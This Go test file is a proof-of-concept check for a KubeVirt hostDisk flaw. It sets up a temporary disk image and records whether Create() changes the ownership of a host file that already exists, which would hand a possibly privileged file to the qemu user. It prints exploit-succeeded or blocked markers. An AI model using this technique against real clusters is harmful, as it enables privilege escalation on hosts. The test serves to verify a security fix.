package hostdisk

import (
	"fmt"
	"os"
	"path"
	"testing"

	"k8s.io/client-go/tools/record"

	v1 "kubevirt.io/api/core/v1"

	ephemeraldiskutils "kubevirt.io/kubevirt/pkg/ephemeral-disk-utils"
	"kubevirt.io/kubevirt/pkg/libvmi"
	"kubevirt.io/kubevirt/pkg/safepath"
)

// recordingOwnershipManager records every ownership change requested, so the
// PoC can observe whether Create() chowns a pre-existing host file.
type recordingOwnershipManager struct {
	unsafeCalls []string
	safeCalls   []string
}

func (m *recordingOwnershipManager) UnsafeSetFileOwnership(file string) error {
	m.unsafeCalls = append(m.unsafeCalls, file)
	return nil
}

func (m *recordingOwnershipManager) SetFileOwnership(file *safepath.Path) error {
	m.safeCalls = append(m.safeCalls, file.String())
	return nil
}

// PoC for CVE-2025-64324 / GHSA (arbitrary host file read+write via hostDisk
// DiskOrCreate ownership bug). For a hostDisk volume of type DiskOrCreate whose
// backing file ALREADY EXISTS, base mountHostDiskAndSetOwnership() skips
// creation but still unconditionally calls
// DefaultOwnershipManager.UnsafeSetFileOwnership(diskPath), chowning an
// existing (potentially privileged) host file to the qemu user (UID 107). The
// fix moves the chown inside the `if !fileExists` branch so a pre-existing file
// is never re-owned (and makes Create a pointer receiver).
func TestPocOracleHostDiskChownExisting(t *testing.T) {
	tempDir, err := os.MkdirTemp("", "poc-hostdisk-")
	if err != nil {
		t.Fatalf("mktemp: %v", err)
	}
	defer os.RemoveAll(tempDir)

	// pvcBaseDir := tempDir, so the resolved disk path lands under tempDir.
	if err := setDiskDirectory(tempDir); err != nil {
		t.Fatalf("setDiskDirectory: %v", err)
	}

	// Pre-create disk.img for "volume1" so fileExists == true at Create time
	// (simulates a host file the attacker points the hostDisk at).
	volDir := path.Join(tempDir, "volume1")
	if err := os.Mkdir(volDir, 0755); err != nil {
		t.Fatalf("mkdir volDir: %v", err)
	}
	imgPath := path.Join(volDir, "disk.img")
	if err := createSparseRaw(imgPath, 1048576); err != nil {
		t.Fatalf("createSparseRaw: %v", err)
	}

	// Install a recording ownership manager and restore afterward.
	orig := ephemeraldiskutils.DefaultOwnershipManager
	rec := &recordingOwnershipManager{}
	ephemeraldiskutils.DefaultOwnershipManager = rec
	defer func() { ephemeraldiskutils.DefaultOwnershipManager = orig }()

	recorder := record.NewFakeRecorder(100)
	root, err := safepath.JoinAndResolveWithRelativeRoot("/")
	if err != nil {
		t.Fatalf("safepath root: %v", err)
	}
	creator := NewHostDiskCreator(recorder, 0, 0, root)

	vmi := libvmi.New(
		libvmi.WithHostDisk("volume1", imgPath, v1.HostDiskExistsOrCreate),
	)

	if err := creator.Create(vmi); err != nil {
		t.Fatalf("Create returned error: %v", err)
	}

	fmt.Printf("ownership changes on a PRE-EXISTING hostDisk file: unsafe=%v safe=%v\n", rec.unsafeCalls, rec.safeCalls)

	if len(rec.unsafeCalls)+len(rec.safeCalls) > 0 {
		fmt.Println("Create() chowned an already-existing host file to the qemu user -> arbitrary host file ownership change")
		fmt.Println("POC_EXPLOIT_SUCCEEDED")
	} else {
		fmt.Println("Create() did not change ownership of the pre-existing file")
		fmt.Println("POC_BLOCKED")
	}
}
